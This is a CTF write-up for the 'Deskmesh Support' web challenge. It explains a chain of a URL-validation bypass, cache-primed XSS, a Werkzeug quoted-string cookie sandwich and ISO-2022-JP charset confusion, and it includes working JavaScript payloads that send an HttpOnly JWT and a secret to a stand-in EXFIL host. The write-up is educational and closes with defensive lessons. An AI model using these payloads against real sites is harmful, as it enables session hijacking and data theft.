---
title: "Deskmesh Support: Cache-Primed XSS, Cookie Sandwich & ISO-2022-JP Charset Confusion"
date: 2026-11-28
tags: [web, xss, cookie-sandwich, charset-confusion, csp-bypass]
ctf: "HYNX"
summary: "How five 'totally fine' micro-mistakes snowball into admin XSS via HTTP cache priming, an HttpOnly JWT heist via Werkzeug's quoted-string cookie sandwich, and a scriptless DOM leak via ISO-2022-JP charset confusion."
draft: false
---

## The Setup: "Totally Hardened" (Famous Last Words)

You know a web challenge is about to take you on a spiritual journey when the description uses the words *"totally hardened"* in quotes.

Deskmesh is an internal support ticketing desk. Tickets get scrubbed before anyone sees them, staff sessions are locked down tight, and the internal status banner isn't even exposed to the internet, all while an admin bot diligently reads every single ticket you file. We get two flags to hunt:

| Entry | Category | Difficulty | What We're Hunting |
| --- | --- | --- | --- |
| **Deskmesh Support (Flag 1)** | Web | Hard | An `HttpOnly` JWT claim minted only when the bot hits `/escalate` |
| **Deskmesh Support (Flag 2)** | Web | Hard | Secret text rendered straight into an internal `:7001/status` page with **no `script-src` at all** |

**Flags captured:**
- Flag 1: `HYNX{qu0t3d_c00k13_s4ndw1ch_0n_rye}`
- Flag 2: `HYNX{1so2022jp_charset_c0nfus10n_w1ns}`

Buckle up. Every single step in this chain looks completely innocent in isolation, and together they fold the entire app like a lawn chair.

---

## Act I: Recon: Two Origins Walk Into One Cookie Jar

Open `src/app.py` and the very first architectural quirk waves at you from across the room. The app boots **two separate Flask servers inside one process**:

| Server | Port | What Lives Here |
| --- | --- | --- |
| Main Desk (`create_main_app`) | `7000` | Auth, ticket queue, ticket JSON API, `/escalate`, admin bot |
| Status Banner (`create_status_app`) | `7001` | Internal "Service Status" page (not published on remote) |

Both listen on `127.0.0.1`. Now pause and appreciate the browser spec lore here:

> Under the **Same-Origin Policy** (RFC 6454), `http://127.0.0.1:7000` and `http://127.0.0.1:7001` are **two completely different origins**, so JavaScript on `:7000` cannot touch `:7001`'s DOM.
>
> Under **HTTP State Management** (RFC 6265), cookies are scoped by **host**, not **port**. Any cookie set for `127.0.0.1` happily rides along to *both* `:7000` and `:7001`.

**Shared cookie jar. Split origins.** Keep that mental model locked in. It is the spine of the entire exploit.

### Reading the Bot's Playbook

Sessions are HS256 JWTs stored in an `HttpOnly` cookie called `auth` (`security.py`, `issue_auth_cookie`). The username `admin` is reserved for the bot. When we trigger `/bot` (`bot_runner.run_agent_bot`), headless Chromium runs a strict 4-step routine:

1. `GET http://127.0.0.1:7001/status` seeds a default `HttpOnly` `banner` cookie (`path=/status`).
2. Logs in as `admin` on `:7000`.
3. `GET http://127.0.0.1:7000/escalate` re-mints the admin JWT with Flag 1 tucked inside.
4. `GET <your URL>`, then chills for ~10 seconds.

How does it validate `<your URL>`? With the oldest trick in the URL-parser graveyard:

```python
if not url.startswith("http://127.0.0.1:7000"):
    raise ValueError(...)
```

Ah yes, `startswith()`. Tell `bot_runner` to visit:

```text
http://127.0.0.1:7000@attacker.example/s1
```

Python sees `http://127.0.0.1:7000` at index 0 and claps politely. Chromium sees `127.0.0.1:7000` as the **userinfo** field (username `127.0.0.1`, password `7000`), shrugs, and navigates straight to `attacker.example/s1` *after* the admin bot has already picked up Flag 1 at `/escalate`.

---

## Act II: The Foothold: Weaponizing a Mis-Typed API + Browser Cache

Before we can abuse the cookie jar, we need JavaScript execution as `admin` on `http://127.0.0.1:7000`.

### Step 1: Spot the Trap (`/queue` is a Decoy)

Tickets are filed via `POST /new` (`assignee` + `body`). Naturally, everyone immediately checks `/queue` (`templates/queue.html`) where the admin reads tickets.

Bad news: `/queue` runs every ticket body through `DOMPurify` under a strict `script-src 'nonce-...'` CSP. You can stare at `/queue` until 4 AM, and scripts still get stripped while inline execution stays dead on arrival. Classic decoy.

### Step 2: Find the Real Sink (`/api/tickets/<id>`)

Now inspect `blueprints/main.py` where the queue actually fetches ticket data:

```python
@main_bp.route("/api/tickets/<ticket_id>", methods=["GET"])
@require_api_auth
def api_ticket(ticket_id):
    action = request.headers.get("X-Desk-Action")
    if action == "view":
        row = get_ticket_for_agent(g.agent_id, ticket_id)
        if not row:
            abort(404)
        resp = make_response(json.dumps({"id": ..., "body": row["body"], ...}))  # <-- raw string!
    elif action == "archive":
        ...
    else:
        abort(400)
    return resp
```

Look closely at that `make_response(json.dumps(...))` line. Passing a raw `str` to Flask's `make_response()` without setting `Content-Type` or using `jsonify()` defaults the `Content-Type` header to **`text/html; charset=utf-8`**.

The bytes look like JSON. Your brain reads JSON. **The browser reads HTML.**

And when an API route forgets to attach a custom CSP, `__init__.py` (`_set_security_headers`) falls back to the global policy:

```http
default-src 'none'; base-uri 'none'; script-src 'unsafe-inline'; style-src 'self';
```

Read that again: `script-src 'unsafe-inline'` on a response served as `text/html`. If we can ever get the browser to render `/api/tickets/<id>` as a top-level document, `<script>...</script>` inside our ticket body executes as `admin` on `:7000`.

### Step 3: Solve the Catch-22 with HTTP Caching

There's just one catch (actually two):

1. Navigating a tab directly to `/api/tickets/<id>` sends **no** `X-Desk-Action: view` header → Flask slams the door with `400 Bad Request`.
2. `/queue`'s `fetch('/api/tickets/<id>', { headers: { 'X-Desk-Action': 'view' } })` *does* get the `200 text/html` payload, except `fetch()` just hands you a string; it doesn't render a document.

So how do we turn a `fetch()` response into a top-level navigation?

**Look at the response headers:** there is **no `Cache-Control: no-store`**. That means Chromium caches the `200 text/html` response from `fetch()`!

1. Pop `/queue` in a window → `/queue`'s own JS runs `fetch('/api/tickets/<id>', { headers: { 'X-Desk-Action': 'view' } })` → our `<script>` ticket lands in the browser's HTTP cache as `text/html`.
2. Navigate the top-level window to `/api/tickets/<id>` → Chromium serves the cached `200 text/html` entry **without** needing the custom header on navigation → `script-src 'unsafe-inline'` lets our `<script>` detonate as `admin` on `:7000`.

### Step 4: Automate the Two-Step in One Bot Visit (`/s1`)

The bot only visits our URL once. So our attacker server turns `/s1` into a tiny 2-hit state machine:

- **Hit #1:** Return HTML that runs `window.open('/queue')` (priming the cache), then redirects itself to a `blob:` URL whose sole purpose in life is `setTimeout(() => history.back(), 1000)`.
- `history.back()` forces the bot's main tab to re-request `/s1`.
- **Hit #2:** Return a `302` redirect straight to `http://127.0.0.1:7000/api/tickets/<XSS_ID>`.

```text
1. Bot logs in as admin → visits /escalate (Flag 1 minted into HttpOnly auth JWT)
2. Bot visits http://127.0.0.1:7000@attacker/s1 (passes startswith)
3. /s1 [Hit 1]: window.open('/queue') → queue JS fetches /api/tickets/ID → text/html cached!
4. /s1 [Hit 1]: navigates to blob: → waits 1s → calls history.back()
5. /s1 [Hit 2]: 302 → http://127.0.0.1:7000/api/tickets/ID
6. Browser serves cached text/html as top-level document → XSS fires as admin on :7000!
```

We have code execution in `admin`'s `:7000` origin. Now let's collect both flags.

---

## Act III: Flag 1: The Quoted-String Cookie Sandwich

**The Problem:** Flag 1 is sitting inside the `admin` bot's `auth` JWT (`clearance` claim), minted when the bot hit `/escalate`. Because `auth` is `HttpOnly`, `document.cookie` returns nothing useful.

**The Leak Channel:** Remember `:7001/status`? It looks like a throwaway "Service Status" banner, except `templates/status.html` renders the `banner` cookie completely unescaped:

```html
<p>{{ banner | safe }}</p>
```

And `:7001` runs on Werkzeug. If you know Werkzeug's cookie parser, your spider-senses should be tingling right now.

### How the Sandwich Works (RFC 6265 Meets Werkzeug)

In Werkzeug's legacy quoted-string cookie parsing, if a cookie value **begins with a double quote `"`**, the parser enters quoted-string mode and **keeps consuming bytes (swallowing `;` separators and every cookie after it) until it finds a closing `"`**.

Wait. Can we force the browser to send cookies in a specific order around the `HttpOnly` `auth` cookie?

**Yes, using `Path` specificity!** Per RFC 6265 §5.4, browsers sort outgoing `Cookie` headers with **longer/more-specific paths first** (and older creation times first for equal paths). If we:

1. **Evict** stray cookies so our ordering is deterministic (`c999`..`c0` set & expired).
2. Set `banner` (`path=/`) starting with an unclosed quote and an open `<img src='https://EXFIL/exfil?data=`.
3. Set our own attacker `auth` cookie scoped to `path=/escalate`, then open `/escalate` as the `admin` bot so the server overwrites the `auth` cookie **with the flag-bearing JWT** (scoped to `/`).
4. Set `dummy` (`path=/`) containing the closing `'"/>` (and closing quote).
5. Navigate the window to `http://127.0.0.1:7001/status`.

Here is the exact payload our XSS ticket runs on `:7000`:

```javascript
// Housekeeping: clear out stray cookies so send order is deterministic
for (let i = 999; i--;) document.cookie = `c${i}=${i};`;
for (let i = 999; i--;) document.cookie = `c${i}=;expires=Thu, 01 Jan 1970 00:00:01 GMT;`;

// 1) Top slice of bread: open quote + unterminated <img> tag
document.cookie = `banner="<img src='https://EXFIL/exfil?data=; domain=127.0.0.1; path=/`;

// Keep our attacker auth scoped to /escalate so admin's fresh auth lands cleanly
document.cookie = `auth=<ATTACKER_JWT>; domain=127.0.0.1; path=/escalate;`;
await sleep(1000);

// 2) The filling: bot hits /escalate as admin+loopback → reissues HttpOnly auth WITH Flag 1
let w = window.open('/escalate');
await sleep(500);

// 3) Bottom slice of bread: close the <img> attribute & tag
document.cookie = `dummy='/>"; domain=127.0.0.1; path=/;`;
await sleep(500);

// 4) Serve the sandwich to :7001
w.location = 'http://127.0.0.1:7001/status';
```

When the bot hits `:7001/status`, Werkzeug sees `banner="...`, keeps reading straight across `; auth=<FLAG_JWT>;`, and stops at `dummy`:

```html
<p><img src='https://EXFIL/exfil?data=; auth=<flag-bearing JWT>; dummy='/></p>
```

The browser dutifully fires a `GET` request to `https://EXFIL/exfil?data=...` trying to load that "image", handing us the `HttpOnly` JWT on a silver platter. No secret key needed: just base64-decode the JWT payload:

```json
{"sub":"...","iat":...,"exp":...,"clearance":"HYNX{qu0t3d_c00k13_s4ndw1ch_0n_rye}"}
```

**Flag 1 down:** `HYNX{qu0t3d_c00k13_s4ndw1ch_0n_rye}`

---

## Act IV: Flag 2: Breaking a Scriptless CSP with ISO-2022-JP Charset Confusion

One flag down, one to go. Now look at Flag 2 on `http://127.0.0.1:7001/status`.

When `/status` is requested from loopback (which the bot satisfies), `blueprints/status.py` renders Flag 2 directly into the HTML page **below** our `banner` reflection point. Easy, right? Just inject `<script>fetch(...)</script>` into `banner`?

Not so fast. Look at the CSP on `/status`:

```http
default-src 'none'; img-src http: https:; style-src 'self';
```

**Zero `script-src`.** No inline scripts, no `eval`, no `script` gadgets. JavaScript is completely dead on `:7001`.

So what *do* we have on `:7001/status`?

1. `banner` is reflected unescaped via `| safe`.
2. The handler runs `unquote_plus()` on `banner`, so `%XX` turns into raw bytes.
3. `img-src http: https:` lets us exfiltrate data inside an `<img src="https://...">` URL!

The catch: Flag 2 is printed *after* our `banner` injection, with normal HTML tags sitting in between. Normally, `<img src="https://EXFIL/exfil?data=` gets closed by the server's own HTML long before it ever reaches the flag.

Unless... we convince the browser to stop treating those HTML tags as HTML.

### Enter 1993: ISO-2022-JP Escape Sequences

If a response doesn't lock down its encoding, `<meta charset='ISO-2022-JP'>` inside the HTML tells the browser's parser to switch into **ISO-2022-JP** (RFC 1468).

ISO-2022-JP is a stateful, modal encoding that uses 3-byte ASCII escape sequences to flip between single-byte ASCII and **JIS X 0208 double-byte characters**:

- `ESC $ @` (`0x1B 0x24 0x40`, or `%1B%24%40`) → *"Everything after this is 2-byte JIS characters. Quotes, `<`, `>`, and `"` are no longer HTML syntax; they're just raw bytes inside the current attribute!"*
- `ESC ( B` (`0x1B 0x28 0x42`) → *"Okay, back to normal ASCII."*

Look at what happens if we inject:

```html
<meta charset='ISO-2022-JP'><img src="https://EXFIL/exfil?data=\x1b$@
```

1. The browser switches to `ISO-2022-JP`.
2. `ESC $ @` flips the parser into double-byte mode right inside `src="...`.
3. Every single byte of HTML after our injection (**including Flag 2**) gets swallowed verbatim as part of the `img` `src` query string!

### Where Does the Closing `ESC ( B` Come From?

If the attribute never closes, the browser won't parse the `<img ...>` tag properly. We need a closing `"` *after* Flag 2.

Check `templates/base.html`: the page footer renders `current_username` inside `<code>{{ current_username }}</code>`, and Jinja's HTML autoescape only touches `< > & " '`, **leaving raw `0x1B` control bytes completely untouched**.

So during registration, we simply create our attacker account with a username ending in `ESC ( B`:

```python
USERNAME = "<5 random letters>" + "\x1B(B"
```

Then from our admin-context XSS on `:7000`, we overwrite `auth` (with our attacker JWT scoped to `/status`, so the footer renders *our* `ESC ( B` username) and plant the ISO-2022-JP `banner` cookie:

```javascript
document.cookie = `auth=<ATTACKER_JWT>; domain=127.0.0.1; path=/status;`;
document.cookie = `banner=<meta charset='ISO-2022-JP'><img src=%22https://EXFIL/exfil?data=%1B%24%40; domain=127.0.0.1; path=/status`;
location = 'http://127.0.0.1:7001/status';
```

Trace the parser state machine as `/status` loads:

```text
banner injects: <meta charset='ISO-2022-JP'><img src="https://EXFIL/exfil?data= + ESC $ @
  └─▶ Browser switches parser to ISO-2022-JP
        └─▶ ESC $ @ enters JIS X 0208 double-byte mode (inside src="...)
              └─▶ All markup + Flag 2 gobbled up as multibyte text inside src
                    └─▶ Footer renders attacker username → emits ESC ( B → back to ASCII!
                          └─▶ Browser sees closing quote / tag end → fires <img> GET to EXFIL
```

The browser requests the image URL, shipping the entire multibyte chunk straight to our exfil server. Decode the stream and out pops Flag 2:

**Flag 2:** `HYNX{1so2022jp_charset_c0nfus10n_w1ns}`

---

## Debrief: Death by Five "Looks Fine" Mistakes

What makes Deskmesh such a satisfying chain is that not a single bug here looks catastrophic on a quick code review:

1. `startswith("http://127.0.0.1:7000")` → bypassed by URL userinfo (`@`).
2. `make_response(json.dumps(...))` → looks like JSON, ships as `text/html`.
3. Missing `Cache-Control: no-store` → turns a header-gated `fetch()` into a top-level cached document.
4. `{{ banner | safe }}` on a second port → shared `127.0.0.1` cookie jar + Werkzeug quoted-string cookie sandwich leaks `HttpOnly` JWTs.
5. Missing `charset=utf-8` lock on `/status` + unescaped control bytes in `current_username` → `ISO-2022-JP` charset confusion bypasses a scriptless CSP.

Big credit to SteakEnthusiast for the original *Unrealistic Client-Side* challenge that inspired this one. If you're building your own CTF web checklist, add **"check `Content-Type` on raw `make_response`"** and **"always set `charset=utf-8` + `Cache-Control: no-store` on sensitive endpoints"** right near the top.
